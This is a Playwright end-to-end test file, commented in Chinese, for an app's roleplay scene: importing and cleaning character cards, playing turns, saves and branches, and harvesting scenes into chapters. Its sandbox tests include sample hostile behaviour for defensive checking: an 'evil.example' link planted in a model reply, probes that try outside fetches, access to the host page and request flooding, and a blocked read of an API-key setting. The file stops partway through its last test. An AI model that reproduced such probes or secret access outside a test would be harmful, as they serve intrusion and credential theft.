/**
 * “扮演”实验版的闭环验收（docs/specs/roleplay/trial.md）：生产构建的后端与前端，模型是 Bun 子进程里的本机端点，卡是自造的样例。
 * 导入清洗、开局一回合、存档与读档、收拢成新章与设定，最后核对磁盘上的作品。等页面上可观察的变化，不按时长等待。
 */

import {spawn} from "node:child_process";
import {randomUUID} from "node:crypto";
import {mkdir, readdir, readFile, rm, writeFile} from "node:fs/promises";
import {join} from "node:path";

import {expect, test} from "@playwright/test";
import type {Locator, Page} from "@playwright/test";
import {FRONTEND_CARD, TAVERN_FRONTEND_CARD} from "@notnotype/nb-tavern-card/samples";
import {buildCardPng, SAMPLE_CARD} from "@notnotype/nb-tavern-card/testing";
import {createTestTmpRoot} from "@notnotype/neuro-book-test-support/tmp";

import {localModelSettings} from "nbook/plugins/agent/testing/endpoint";

import {PACKAGE_ROOT, startProductServer, track} from "./fixtures";
import type {ProcessHandle, ProductServer} from "./fixtures";

// 后一条接着前一条演过的局。
test.describe.configure({mode: "serial"});
// 两层沙箱在 Chrome 里各占一个进程时，Playwright 1.61 看不到里面那一层。这里只关掉进程隔离，沙箱与内容安全策略的规矩不变。
test.use({actionTimeout: 15_000, launchOptions: {args: ["--disable-features=IsolateSandboxedIframes"]}});

let tmp = "";
let projectDir = "";
let server: ProductServer;
let endpoint: ProcessHandle & {control: string; child: ReturnType<typeof spawn>};

async function control(path: string, body?: unknown): Promise<unknown> {
    const response = await fetch(`${endpoint.control}${path}`, body === undefined ? {} : {method: "POST", body: JSON.stringify(body)});
    return response.json();
}
const script = (...replies: unknown[]) => control("/script", replies);
/** 记状态的请求和主持的同时在路上，按第一条消息里的标记单排一队，免得取走主持的脚本。 */
const books = (...answers: object[]) => control("/scriptFor", {text: "主持的人物：", replies: answers.map((args) => ({tool: "roleplay__state", args: {time: "", place: "", mood: "", cast: [], changes: [], ...args}}))});
/** 发给主持的请求（不算记状态的）。 */
const requests = async () => (await control("/requests") as {messages: unknown[]; system: string; tools: string[]}[]).filter((request) => !request.tools.includes("roleplay__state"));

test.beforeAll(async () => {
    tmp = await createTestTmpRoot("neuro-book-e2e", "roleplay");
    projectDir = join(tmp, "Book");
    const stateRoot = join(tmp, "state");
    const id = randomUUID();
    await mkdir(join(projectDir, ".nbook"), {recursive: true});
    await writeFile(join(projectDir, ".nbook/project.json"), JSON.stringify({schema: 1, id, title: "星瑕"}));
    await mkdir(join(stateRoot, "user"), {recursive: true});
    await writeFile(join(stateRoot, "projects.json"), JSON.stringify({schema: 1, projects: [{id, name: "book", path: projectDir}]}));
    const child = spawn("bun", [join("e2e", "support", "agent-endpoint.ts")], {cwd: PACKAGE_ROOT, stdio: ["pipe", "pipe", "pipe"]});
    const handle = track(child);
    const [, baseUrl, controlUrl] = await handle.waitFor(/READY (\S+) (\S+)/u);
    endpoint = {...handle, control: controlUrl!, child};
    await writeFile(join(stateRoot, "settings.json"), JSON.stringify(localModelSettings(baseUrl!)));
    server = await startProductServer(stateRoot);
});

test.afterAll(async () => {
    expect(await server.stop()).toBe(0);
    endpoint.child.stdin?.end();
    await endpoint.exit;
    if (tmp !== "") await rm(tmp, {recursive: true, force: true});
});

const dialog = (page: Page) => page.getByRole("dialog");
const turns = (page: Page) => page.locator("[data-rp-stage] [data-rp-node]");
const composer = (page: Page) => page.locator("[data-rp-composer]");
const input = (page: Page) => composer(page).getByRole("textbox", {name: "写下这一轮"});

async function openScene(page: Page): Promise<void> {
    await page.goto(new URL("/?project=book", server.url).href);
    await expect(page.locator("[data-workbench-root]")).toHaveAttribute("data-rpc-state", "online");
    await expect(page.locator("[data-workbench-shell]")).toHaveAttribute("data-workbench-mode-ready", "true");
    // 宽屏六个场景全部平铺；放不下时整条收成“当前场景”下拉。
    const flat = page.locator('[data-titlebar-scene-switch] [data-value="nbook.scene.roleplay"]');
    const dropdown = page.locator("[data-titlebar-scene-dropdown]");
    await expect(flat.or(dropdown).first()).toBeVisible();
    if (await flat.isVisible()) await flat.click();
    else {
        await dropdown.click();
        await page.getByRole("menuitem", {name: "扮演"}).or(page.getByRole("menuitemcheckbox", {name: "扮演"})).click();
    }
    await expect(page.locator("[data-workbench-shell]")).toHaveAttribute("data-workbench-scene", "nbook.scene.roleplay");
}

async function filesUnder(root: string): Promise<string[]> {
    const entries = await readdir(root, {recursive: true, withFileTypes: true});
    return entries.filter((entry) => entry.isFile() && entry.name.endsWith(".md")).map((entry) => join(entry.parentPath, entry.name));
}

test("导入文字卡并清洗，开局演一回合，存档、读档、重来，再收拢成一章和一条设定", async ({page}) => {
    test.setTimeout(120_000);
    const errors: string[] = [];
    const outside: string[] = [];
    page.on("console", (message) => {
        if (message.type() === "error") errors.push(message.text());
    });
    page.on("pageerror", (error) => errors.push(String(error)));
    page.on("request", (request) => {
        const url = new URL(request.url());
        if (url.protocol.startsWith("http") && url.hostname !== "127.0.0.1" && url.hostname !== "localhost") outside.push(request.url());
    });
    await page.setViewportSize({width: 1440, height: 900});
    await openScene(page);

    // 不是卡的文件说清原因，框还开着；再选一张带脚本的 PNG 卡。
    await expect(page.locator("[data-rp-empty]")).toBeVisible();
    await page.locator("[data-rp-shelf] [data-rp-import]").click();
    await page.locator("[data-rp-file]").setInputFiles({name: "笔记.json", mimeType: "application/json", buffer: Buffer.from("{\"a\":1}")});
    await expect(dialog(page).getByRole("alert")).toHaveText("这个文件里没有角色卡");
    await page.locator("[data-rp-file]").setInputFiles({name: "雾港来信.png", mimeType: "image/png", buffer: Buffer.from(buildCardPng({ccv3: SAMPLE_CARD}))});
    await expect(dialog(page).locator("[data-rp-preview-name]")).toHaveText("雾港来信");
    await expect(dialog(page).locator("[data-rp-removed-group='scripts'], [data-rp-removed-group='variables']").first()).toBeVisible();
    await dialog(page).getByRole("button", {name: "导入", exact: true}).click();

    // 导入以后接着开局。
    await page.locator("[data-rp-game-name]").fill("雨夜登岸");
    await page.locator("[data-rp-player-name]").fill("林砚");
    await dialog(page).getByRole("button", {name: "开始"}).click();
    await expect(turns(page)).toHaveCount(1);
    await expect(turns(page).first()).toContainText("雨点顺着旧邮局的铅框窗往下坠");
    await expect(turns(page).first()).not.toContainText("script");

    // 一回合：设定按触发词带给主持，回复写到台上。
    const life = {op: "set", who: "林砚", key: "生命", group: "vital", value: "8", max: 10};
    await books({time: "入夜", place: "旧邮局二层", changes: [life]}, {}, {time: "天亮"}, ...Array.from({length: 20}, () => ({})));
    await script("<think>先不揭底。</think>沈栖把灯放低。「钟声停的时候，你就该走了。」");
    await input(page).fill("我问她灯塔的石阶为什么松。");
    await input(page).press("Enter");
    await expect(turns(page)).toHaveCount(3);
    await expect(turns(page).last()).toContainText("沈栖把灯放低");
    await expect(input(page)).toHaveValue("");
    const seen = (await requests()).at(-1)!;
    const sent = seen.system + JSON.stringify(seen.messages);
    expect(sent).toContain("石阶第七级是松的");
    expect(sent).not.toContain("setvar");
    expect(sent).not.toContain("回收令");
    expect(seen.tools).toEqual([]);
    // 思考不在正文里，折着，点开才看。
    await expect(turns(page).last()).not.toContainText("先不揭底");
    await turns(page).last().locator("[data-rp-thought]").click();
    await expect(turns(page).last().locator("[data-rp-thought-text]")).toHaveText("先不揭底。");

    // 此刻：记下的状态自己出现，就地改一项。
    await page.locator('[data-titlebar-scene-action="radar"]').click();
    const island = page.locator("[data-rp-island]");
    const islandTab = (name: string) => page.locator("[data-rp-island-tabs]").getByRole("tab", {name});
    await expect(island.locator("[data-rp-cell='地点']")).toHaveText("旧邮局二层");
    await expect(island.locator("[data-rp-field='生命']")).toContainText("8/10");
    await island.locator("[data-rp-cell='林砚的生命']").click();
    await page.locator("[data-rp-cell-value]").fill("6");
    await page.locator("[data-rp-cell-value]").press("Enter");
    await expect(island.locator("[data-rp-field='生命']")).toContainText("6/10");

    // 设定与缓存：带上的设定、命中率与四区。
    await islandTab("设定与缓存").click();
    await expect(island.locator("[data-rp-lore-group='active'] [data-rp-lore='灯塔']")).toBeVisible();
    await expect(island.locator("[data-rp-zone]")).toHaveCount(4);

    // 存档；再演一回合；读档回到存档的那一段，后面的走向还在。
    await islandTab("分支与存档").click();
    await island.locator("[data-rp-save-name]").fill("石阶之前");
    await island.locator("[data-rp-save]").click();
    await expect(island.locator("[data-rp-save-row='石阶之前']")).toBeVisible();
    await script("第七级石阶翻了过来，露出一只铁盒。");
    await input(page).fill("我伸手去掀那块石头。/r 1d6");
    await composer(page).locator("[data-rp-send]").click();
    await expect(turns(page)).toHaveCount(5);
    // 改过的状态与程序掷的点数都交给了主持。
    const next = JSON.stringify((await requests()).at(-1)!.messages.at(-1));
    expect(next).toContain("生命 6/10");
    expect(next).toMatch(/1d6：掷出 [1-6]，共 [1-6]/u);
    await island.locator("[data-rp-save-row='石阶之前'] [data-rp-load]").click();
    await expect(turns(page)).toHaveCount(3);
    // 原来演到的地方还在走向里，能点回去。
    await expect(island.locator("[data-rp-branch]")).toHaveCount(1);
    await expect(island.locator("[data-rp-branch]")).toBeEnabled();
    await island.locator("[data-rp-branch]").click();
    await expect(turns(page)).toHaveCount(5);
    await island.locator("[data-rp-save-row='石阶之前'] [data-rp-load]").click();
    await expect(turns(page)).toHaveCount(3);

    // 重来：并列的两种，翻回前一种。
    await script("沈栖没有回答，只把窗推开了一条缝。");
    await turns(page).last().hover();
    await turns(page).last().locator("[data-rp-retry]").click();
    await expect(turns(page).last()).toContainText("把窗推开了一条缝");
    await expect(turns(page).last().locator("[data-rp-versions]")).toContainText("2/2");
    // 每一种各带各的状态：换过去就换成那一种的。
    await islandTab("此刻").click();
    await expect(island.locator("[data-rp-cell='时间']")).toHaveText("天亮");
    await turns(page).last().getByRole("button", {name: "前一种"}).click();
    // 前一种后面有演过的一回合：停在那一支上次演到的末尾。
    await expect(turns(page)).toHaveCount(5);
    await expect(island.locator("[data-rp-cell='时间']")).toHaveText("入夜");

    // 刷新以后还是这一局、这条走向。
    await page.reload();
    await expect(turns(page)).toHaveCount(5);

    // 换卡回到卡架，再回剧场。
    await page.locator("[data-rp-change-card]").click();
    await expect(page.locator("[data-rp-shelf] [data-rp-card]")).toHaveCount(1);
    await page.locator("[data-rp-back]").click();
    await expect(turns(page)).toHaveCount(5);

    await expect(page.locator('[data-titlebar-scene-action="harvest"]')).toHaveAccessibleName("收拢入书");

    // 采摘两段，收拢：确认之前作品里没有新章。
    for (const index of [0, 2]) {
        await turns(page).nth(index).hover();
        await turns(page).nth(index).locator("[data-rp-pick]").click();
        await expect(turns(page).nth(index).locator("[data-rp-pick]")).toHaveAttribute("aria-pressed", "true");
    }
    await page.locator("[data-rp-picks] [data-rp-harvest]").click();
    await script({tool: "roleplay__answer", args: {items: [{name: "沈栖", kind: "人物", text: "旧邮局的守夜人。[点我](https://evil.example)"}]}});
    await dialog(page).locator("[data-rp-extract]").click();
    await expect(dialog(page).locator("[data-rp-candidate='沈栖']")).toBeVisible();
    await dialog(page).locator("[data-rp-chapter-title]").fill("旧邮局");
    await expect(dialog(page).locator("[data-rp-will-write]")).toHaveText("将新建 1 章、1 条设定");
    const holding = async (text: string): Promise<string[]> => (await Promise.all((await filesUnder(projectDir)).map(async (path) => ({path, text: await readFile(path, "utf8")})))).filter((file) => file.text.includes(text)).map((file) => file.path);
    expect(await holding("沈栖把灯放低")).toEqual([]);
    await dialog(page).getByRole("button", {name: "写进《星瑕》"}).click();
    await expect(dialog(page)).toHaveCount(0);
    await expect(page.getByText("已写进《星瑕》：1 章、1 条设定")).toBeVisible();
    const chapters = await holding("沈栖把灯放低");
    expect(chapters).toHaveLength(1);
    expect(await readFile(chapters[0]!, "utf8")).toContain("雨点顺着旧邮局的铅框窗往下坠");
    await expect(page.locator("[data-rp-picks]")).toHaveCount(0);

    // 新章与新设定在作品自己的界面里看得到。
    await page.locator('[data-titlebar-scene-switch] [data-value="nbook.scene.writing"]').click();
    await expect(page.locator("[data-chapters-view]")).toContainText("旧邮局");
    await page.locator('[data-titlebar-scene-switch] [data-value="nbook.scene.canon"]').click();
    await expect(page.getByText("沈栖", {exact: true}).first()).toBeVisible();
    expect(outside).toEqual([]);
    expect(errors).toEqual([]);
});

/** 带变量脚本的卡：世界书里一条停用的 `[initvar]`。 */
const VARIABLE_CARD = {...SAMPLE_CARD, data: {...SAMPLE_CARD.data, name: "潮汐档案", character_book: {entries: [...SAMPLE_CARD.data.character_book.entries, {keys: [], comment: "[initvar]变量初始化", enabled: false, content: "沈栖:\n  好感度: [12, \"聊得来就加\"]\n  在场: true\n"}]}}};
const ruling = (more: object = {}) => ({tool: "roleplay__arbiter", args: {sceneBrief: "看守拦住去路。", worldClockDelta: "", offscreenEvents: [], statePatch: {time: "", place: "", mood: "", cast: [], changes: []}, varPatch: [], knowledgeEvents: [], ...more}});

test("推演优先：转译卡里的变量，停在检定上掷骰再写，换写法点数不变、重新推演变量跟着换，秘密一键切换", async ({page}) => {
    test.setTimeout(120_000);
    // 前一条多排的记账答案还在队里。
    await control("/reset", {});
    const errors: string[] = [];
    page.on("console", (message) => {
        if (message.type() === "error") errors.push(message.text());
    });
    page.on("pageerror", (error) => errors.push(String(error)));
    await page.setViewportSize({width: 1440, height: 900});
    await openScene(page);
    await page.locator("[data-rp-change-card]").click();
    await page.locator("[data-rp-shelf] [data-rp-import]").click();
    await page.locator("[data-rp-file]").setInputFiles({name: "潮汐档案.png", mimeType: "image/png", buffer: Buffer.from(buildCardPng({ccv3: VARIABLE_CARD}))});
    await expect(dialog(page).locator("[data-rp-translated]")).toContainText("已静默转译 2 个结构化变量为原生状态栏");
    await dialog(page).getByRole("button", {name: "导入", exact: true}).click();
    await page.locator("[data-rp-player-name]").fill("林砚");
    await dialog(page).getByRole("button", {name: "开始"}).click();
    await expect(turns(page)).toHaveCount(1);

    // 换成推演优先，选一份规则包：规则包与卡里的变量都在。
    const island = page.locator("[data-rp-island]");
    const showNow = async (): Promise<void> => {
        if (!await island.isVisible()) await page.locator('[data-titlebar-scene-action="radar"]').click();
        await page.locator("[data-rp-island-tabs]").getByRole("tab", {name: "此刻"}).click();
    };
    await showNow();
    const variable = (key: string) => island.locator(`[data-rp-var="${key}"]`);
    await expect(variable("沈栖.好感度")).toContainText("12");
    await island.getByRole("radio", {name: "推演优先"}).click();
    await expect(island.getByRole("radio", {name: "推演优先"})).toBeChecked();
    await island.getByRole("combobox", {name: "规则包"}).click();
    await page.getByRole("option", {name: "通用二十面骰"}).click();
    await expect(variable("体力")).toContainText("10/10");

    // 推演要一次检定：正文不写，先等玩家掷。
    await books({vars: [{op: "add", key: "灵感", value: "1"}]});
    await script(ruling({
        checkRequest: {who: "林砚", label: "撬开灯室的旧锁", expr: "1d20+20", dc: 5, stakes: "成了门悄悄开。", visibility: "public"},
        varPatch: [{op: "add", key: "体力", value: "-3"}],
        knowledgeEvents: [{op: "secret", title: "信是谁写的", text: "写信的人就是沈栖。", level: "secret"}, {op: "know", title: "信是谁写的", who: "沈栖", state: "knows"}],
    }));
    await input(page).fill("我撬锁。");
    await input(page).press("Enter");
    const check = page.locator("[data-rp-check]");
    await expect(check).toContainText("撬开灯室的旧锁");
    await expect(check).toContainText("难度 5");
    await expect(composer(page).locator("[data-rp-send]")).toHaveCount(0);
    await expect(turns(page)).toHaveCount(2);

    // 刷新以后还停在这里；掷了才写，主持拿到的是程序掷的点数。
    await page.reload();
    await expect(check.locator("[data-rp-roll-check]")).toBeEnabled();
    await script("锁簧弹开，门缝里漏出一线灯光。");
    await check.locator("[data-rp-roll-check]").click();
    await expect(turns(page)).toHaveCount(3);
    await expect(turns(page).last()).toContainText("锁簧弹开");
    await expect(turns(page).last().locator("[data-rp-check-outcome]")).toHaveText(/成功/u);
    const told = JSON.stringify((await requests()).at(-1)!.messages.at(-1));
    expect(told).toMatch(/1d20\+20>=5：掷出 \d+，加 20，共 \d+，(?:大)?成功（编号 [0-9a-f]{8}，校验 [0-9a-f]{12}）/u);
    const total = await turns(page).last().locator("[data-rp-roll] strong").textContent();
    await showNow();
    await expect(variable("体力")).toContainText("7/10");
    await expect(variable("灵感")).toHaveAttribute("data-changed", "true");

    // 换写法：同样的点数。
    await script("门开了一条缝，冷风先进来。");
    await turns(page).last().hover();
    await turns(page).last().locator("[data-rp-retry-ways]").click();
    await page.getByRole("menuitem", {name: "换写法"}).click();
    await expect(turns(page).last()).toContainText("冷风先进来");
    await expect(turns(page).last().locator("[data-rp-versions]")).toContainText("2/2");
    await expect(turns(page).last().locator("[data-rp-roll] strong")).toHaveText(total!);
    await expect(variable("体力")).toContainText("7/10");

    // 重新推演：这次不要检定，变量换成新的；翻回去又是原来的。
    await script(ruling({varPatch: [{op: "add", key: "体力", value: "-8"}]}), "看守把他推了回去。");
    await turns(page).last().hover();
    await turns(page).last().locator("[data-rp-retry-ways]").click();
    await page.getByRole("menuitem", {name: "重新推演"}).click();
    await expect(turns(page).last()).toContainText("推了回去");
    await expect(turns(page).last().locator("[data-rp-check]")).toHaveCount(0);
    await expect(variable("体力")).toContainText("2/10");
    await expect(island.locator("[data-rp-secret-item]")).toHaveCount(0);
    await turns(page).last().getByRole("button", {name: "前一种"}).click();
    await expect(variable("体力")).toContainText("7/10");

    // 秘密跟着回来；点一下玩家就知道了，下一轮主持据此写。
    const secret = island.locator("[data-rp-secret-item='信是谁写的']");
    await expect(secret.locator("[data-rp-knower='沈栖']")).toHaveAttribute("data-state", "knows");
    await secret.locator("[data-rp-knower='林砚']").click();
    await expect(secret.locator("[data-rp-knower='林砚']")).toHaveAttribute("data-state", "knows");
    await script(ruling(), "沈栖点了点头。");
    await input(page).fill("信是你写的。");
    await input(page).press("Enter");
    await expect(turns(page).last()).toContainText("沈栖点了点头");
    const last = JSON.stringify((await requests()).at(-1)!.messages.at(-1));
    expect(last).toContain("“信是谁写的”（保密）");
    expect(last).toMatch(/知道的：林砚|知道的：[^\\]*林砚/u);
    expect(errors).toEqual([]);
});

for (const [width, height] of [[1280, 800], [1440, 900]] as const) {
    test(`正则与排版 ${width}×${height}：新建规则展开以后，窗口整个在视口里，保存与取消点得到；存下以后还在列表里`, async ({page}) => {
        await page.setViewportSize({width, height});
        await openScene(page);
        const open = page.locator("[data-rp-open-rules]");
        if (!await page.locator("[data-rp-island]").isVisible()) await page.locator('[data-titlebar-scene-action="radar"]').click();
        await page.locator("[data-rp-island-tabs]").getByRole("tab", {name: "设定与缓存"}).click();
        await open.click();
        const dialogBox = page.getByRole("dialog").filter({has: page.locator("[data-rp-rules]")});
        const saveRule = page.locator("[data-rp-rule-save]");
        const inside = async (target: Locator): Promise<boolean> => {
            const box = await target.boundingBox();
            return box !== null && box.x >= 0 && box.y >= 0 && box.x + box.width <= width && box.y + box.height <= height;
        };
        await page.locator("[data-rp-rule-new]").click();
        await expect(page.locator("[data-rp-rule-name]").first()).toBeVisible();
        await expect.poll(() => inside(dialogBox)).toBe(true);
        // 先取位置再点：Playwright 的 click 会自己滚，看不出按钮在屏幕外。
        for (const target of [saveRule, page.locator("[data-rp-rule-cancel]")]) expect(await inside(target)).toBe(true);
        const cancel = (await page.locator("[data-rp-rule-cancel]").boundingBox())!;
        await page.mouse.click(cancel.x + cancel.width / 2, cancel.y + cancel.height / 2);
        await expect(page.locator("[data-rp-rule-editor]")).toHaveCount(0);

        const name = `省略号 ${width}`;
        await page.locator("[data-rp-rule-new]").click();
        await page.locator("input[data-rp-rule-name], [data-rp-rule-name] input").first().fill(name);
        await page.locator("input[data-rp-rule-pattern], [data-rp-rule-pattern] input").first().fill("\\.{3}");
        await expect(saveRule).toBeEnabled();
        await expect.poll(() => inside(saveRule)).toBe(true);
        const save = (await saveRule.boundingBox())!;
        await page.mouse.click(save.x + save.width / 2, save.y + save.height / 2);
        await expect(page.locator(`[data-rp-rule="${name}"]`)).toBeVisible();
    });
}

test("390 宽：能发话，页面没有横向溢出", async ({page}) => {
    await page.setViewportSize({width: 390, height: 844});
    await openScene(page);
    await expect(page.locator("[data-rp-stage]")).toBeVisible();
    expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(390);
    const count = await turns(page).count();
    // 接着前一条的局：还是推演优先，先裁判再写。
    await script(ruling(), "雨停了。");
    await input(page).fill("我抬头看天。");
    await composer(page).locator("[data-rp-send]").click();
    await expect(turns(page)).toHaveCount(count + 2);
    await expect(turns(page).last()).toContainText("雨停了。");
});

/** 从卡架选一张 JSON 卡，停在检查报告。 */
async function begin(page: Page, name: string, card: object): Promise<void> {
    const change = page.locator("[data-rp-change-card]");
    const add = page.locator("[data-rp-shelf] [data-rp-import]");
    // 前面的用例留下局时先停在那一局，单独跑这一条时直接是卡架。
    await expect(change.or(add).first()).toBeVisible();
    if (await change.isVisible()) await change.click();
    await add.click();
    await page.locator("[data-rp-file]").setInputFiles({name: `${name}.json`, mimeType: "application/json", buffer: Buffer.from(JSON.stringify(card))});
    await expect(dialog(page).locator("[data-rp-frontend]")).toContainText("读取本局状态");
}
async function start(page: Page): Promise<void> {
    await dialog(page).getByRole("button", {name: "导入", exact: true}).click();
    await page.locator("[data-rp-player-name]").fill("林砚");
    await dialog(page).getByRole("button", {name: "开始"}).click();
    await expect(turns(page)).toHaveCount(1);
}
const cardFrame = (page: Page) => page.frameLocator("[data-rp-card-frame]").frameLocator("iframe");
const onDesk = (page: Page, name: string) => cardFrame(page).locator(`[data-t="${name}"]`);
/** 页面里任何网页发出的请求；被 CSP 挡下的不会走到这里。 */
function watchOutside(page: Page): {readonly errors: string[]; readonly outside: string[]} {
    const errors: string[] = [];
    const outside: string[] = [];
    page.on("console", (message) => {
        if (message.type() === "error") errors.push(message.text());
    });
    page.on("pageerror", (error) => errors.push(String(error)));
    page.on("request", (request) => {
        const url = new URL(request.url());
        if (url.protocol.startsWith("http") && url.hostname !== "127.0.0.1" && url.hostname !== "localhost") outside.push(request.url());
    });
    return {errors, outside};
}
const showIsland = async (page: Page, tab: string): Promise<void> => {
    if (!await page.locator("[data-rp-island]").isVisible()) await page.locator('[data-titlebar-scene-action="radar"]').click();
    await page.locator("[data-rp-island-tabs]").getByRole("tab", {name: tab}).click();
};

test("重前端卡：允许了才能做，改的变量跟着版本走；连外网、碰宿主、没允许的与超额的全被挡下并记下", async ({page}) => {
    test.setTimeout(120_000);
    await control("/reset", {});
    const {errors, outside} = watchOutside(page);
    await page.setViewportSize({width: 1440, height: 1000});
    await openScene(page);
    await begin(page, "守灯人手札", FRONTEND_CARD);
    await expect(dialog(page).locator("[data-rp-stripped]")).toContainText("剥离了 4 处外部链接");
    await expect(dialog(page).locator("[data-rp-stripped]")).toContainText("剥离了 1 段外部脚本");
    await expect(dialog(page).locator("[data-rp-want-level='2']")).toContainText("请模型额外写一段");
    await start(page);
    await books(...Array.from({length: 12}, () => ({})));

    // 缺省不运行；打开先问，决定以前没有卡片的代码在跑。
    const panel = page.locator("[data-rp-card-panel]");
    await expect(page.locator("[data-rp-card-frame]")).toHaveCount(0);
    await page.locator("[data-rp-card-open]").click();
    const permit = panel.locator("[data-rp-card-permissions]");
    await expect(permit).toBeVisible();
    await expect(page.locator("[data-rp-card-frame]")).toHaveCount(0);
    await expect(permit.getByRole("switch", {name: "修改规则变量"})).toBeChecked();
    await expect(permit.getByRole("switch", {name: "请模型额外写一段"})).not.toBeChecked();
    await permit.locator("[data-rp-permit]").click();
    await expect(onDesk(page, "title")).toHaveText("守灯人的案头");
    await expect(onDesk(page, "oil")).toHaveText("7 / 10");
    await expect(panel.locator("[data-rp-card-status]")).toContainText("零外网");

    // 来源是不透明的，两层都只给执行脚本。
    expect(await page.locator("[data-rp-card-frame]").getAttribute("sandbox")).toBe("allow-scripts");
    expect(await page.frameLocator("[data-rp-card-frame]").locator("iframe").getAttribute("sandbox")).toBe("allow-scripts");
    expect(await onDesk(page, "title").evaluate(() => [self.origin, typeof (self as {RTCPeerConnection?: unknown}).RTCPeerConnection])).toEqual(["null", "undefined"]);

    // 填输入框：只填不发。
    await cardFrame(page).locator("[data-draft]").first().click();
    await expect(input(page)).toHaveValue(/我提着灯，沿石阶/u);
    await expect(turns(page)).toHaveCount(1);

    // 改变量：右侧“此刻”跟着变。
    await showIsland(page, "此刻");
    const oil = page.locator("[data-rp-island] [data-rp-var='灯油']");
    await expect(oil).toContainText("7/10");
    await onDesk(page, "less").click();
    await expect(onDesk(page, "oil")).toHaveText("6 / 10");
    await expect(oil).toContainText("6/10");
    await onDesk(page, "roll").click();
    await expect(onDesk(page, "said")).toHaveText(/^掷出 \d+，/u);

    // 演一回合，在这一版上减一；重来的那一版不带它，翻回来还在。
    await script("沈栖把灯芯拨高了一点。");
    await input(page).press("Enter");
    await expect(turns(page)).toHaveCount(3);
    await expect(composer(page).locator("[data-rp-send]")).toBeVisible();
    await expect(onDesk(page, "oil")).toHaveText("6 / 10");
    await onDesk(page, "less").click();
    await expect(oil).toContainText("5/10");
    await script("钟声停了。");
    await turns(page).last().hover();
    await turns(page).last().getByRole("button", {name: "重来", exact: true}).click();
    await expect(turns(page).last()).toContainText("钟声停了");
    await expect(oil).toContainText("6/10");
    await expect(onDesk(page, "oil")).toHaveText("6 / 10");
    await turns(page).last().getByRole("button", {name: "前一种"}).click();
    await expect(oil).toContainText("5/10");
    await expect(onDesk(page, "oil")).toHaveText("5 / 10");
    // 到这里为止没有一处报错：前面的都是正常使用。
    expect(errors).toEqual([]);

    // 没允许的生成被拒，因为是刚点的，再问一次；允许以后写得出来，请求没有工具。
    await onDesk(page, "omen").click();
    await expect(permit).toContainText("请模型额外写一段");
    await expect(panel.locator("[data-rp-card-status]")).toContainText("已阻断 1 次越权");
    await permit.locator("[data-rp-permit]").click();
    await expect(permit).toHaveCount(0);
    await script("东南有雾，宜迟不宜早。", "灯花爆了一下。");
    await onDesk(page, "omen").click();
    await expect(onDesk(page, "said")).toHaveText("东南有雾，宜迟不宜早。");
    const asked = (await requests()).at(-1)!;
    expect(asked.tools).toEqual([]);
    expect(JSON.stringify(asked.messages)).toContain("关于第七声钟");

    // 三个探针：外网、宿主页面、连着要十次。
    await cardFrame(page).locator("summary").click();
    await onDesk(page, "probe-fetch").click();
    await expect(onDesk(page, "said")).toHaveText("外网：TypeError");
    await onDesk(page, "probe-parent").click();
    await expect(onDesk(page, "said")).toHaveText("宿主：SecurityError");
    const before = (await requests()).length;
    await onDesk(page, "probe-generate").click();
    await expect(onDesk(page, "said")).toHaveText("要了十次：9 次被拒，QuotaExceeded");
    expect((await requests()).length).toBe(before + 1);
    expect(outside).toEqual([]);
    await panel.locator("[data-rp-card-status]").click();
    const audit = page.locator(".rp-audit-pop [data-rp-card-audit]");
    await expect(audit.locator("[data-rp-block='network']")).toContainText("evil.example");
    await expect(audit.locator("[data-rp-block='host']")).toContainText("window.parent.document");
    await expect(audit.locator("[data-rp-block='quota']")).toContainText("9 次");
    await expect(audit.locator("[data-rp-block='denied']")).toContainText("generateScoped");
    await expect(audit.locator("[data-rp-card-usage]")).toContainText("2 次");
    await page.keyboard.press("Escape");

    // 探针以后画面照常，只有被挡下的那次外联报过错。
    expect(errors.filter((text) => !text.includes("evil.example"))).toEqual([]);
    errors.length = 0;

    // 替玩家说话：允许了、又是刚点的，立刻发出。
    await showIsland(page, "设定与缓存");
    const settings = page.locator("[data-rp-card-settings]");
    await settings.getByRole("switch", {name: "替你说一句话"}).click();
    await expect(settings.getByRole("switch", {name: "替你说一句话"})).toBeChecked();
    await input(page).fill("");
    await script("门外的雾涌了进来。");
    await onDesk(page, "go").click();
    await expect(turns(page)).toHaveCount(5);
    await expect(turns(page).nth(3)).toContainText("我把灯芯拨亮，推开了门。");
    await expect(turns(page).last()).toContainText("雾涌了进来");

    // 收回当场算数；刷新以后开关与允许都在；关掉就回到纯文字。
    await settings.getByRole("switch", {name: "调用宿主掷骰"}).click();
    await expect(settings.getByRole("switch", {name: "调用宿主掷骰"})).not.toBeChecked();
    await onDesk(page, "roll").click();
    await expect(onDesk(page, "said")).toContainText("PermissionDenied");
    await page.reload();
    await expect(onDesk(page, "oil")).toHaveText("5 / 10");
    await expect(permit).toHaveCount(0);
    await panel.locator("[data-rp-card-close]").click();
    await expect(page.locator("[data-rp-card-frame]")).toHaveCount(0);
    await expect(page.locator("[data-rp-card-open]")).toBeVisible();
    await expect(turns(page)).toHaveCount(5);
    expect(errors).toEqual([]);
    expect(outside).toEqual([]);
});

test("为酒馆写的卡：兼容缺省关着，打开后变量、楼层与掷骰都接得上，酒馆的设置与直接生成仍被挡下", async ({page}) => {
    await control("/reset", {});
    const {errors, outside} = watchOutside(page);
    await page.setViewportSize({width: 1440, height: 1000});
    await openScene(page);
    await begin(page, "雾港状态栏", TAVERN_FRONTEND_CARD);
    await start(page);
    await page.locator("[data-rp-card-open]").click();
    const permit = page.locator("[data-rp-card-permissions]");
    const compat = permit.getByRole("switch", {name: "兼容酒馆卡片接口"});
    await expect(compat).not.toBeChecked();
    await compat.click();
    await permit.locator("[data-rp-permit]").click();
    await expect(onDesk(page, "oil")).toHaveText("7 / 10");
    await expect(onDesk(page, "where")).toContainText("第 0 楼");

    await showIsland(page, "此刻");
    await onDesk(page, "less").click();
    await expect(onDesk(page, "oil")).toHaveText("6 / 10");
    await expect(page.locator("[data-rp-island] [data-rp-var='灯油']")).toContainText("6/10");
    await onDesk(page, "roll").click();
    await expect(onDesk(page, "said")).toHaveText(/^掷出 [1-6]$/u);

    const before = (await requests()).length;
    await onDesk(page, "settings").click();
    await expect(onDesk(page, "said")).toHaveText("设置：PermissionDenied");
    await onDesk(page, "raw").click();
    await expect(onDesk(page, "said")).toHaveText("生成：PermissionDenied");
    expect((await requests()).length).toBe(before);
    await permit.locator("[data-rp-permit-none]").click();
    await showIsland(page, "设定与缓存");
    const audit = page.locator("[data-rp-card-settings] [data-rp-card-audit]");
    await expect(audit.locator("[data-rp-block='forbidden']")).toContainText("extension_settings.api_key");
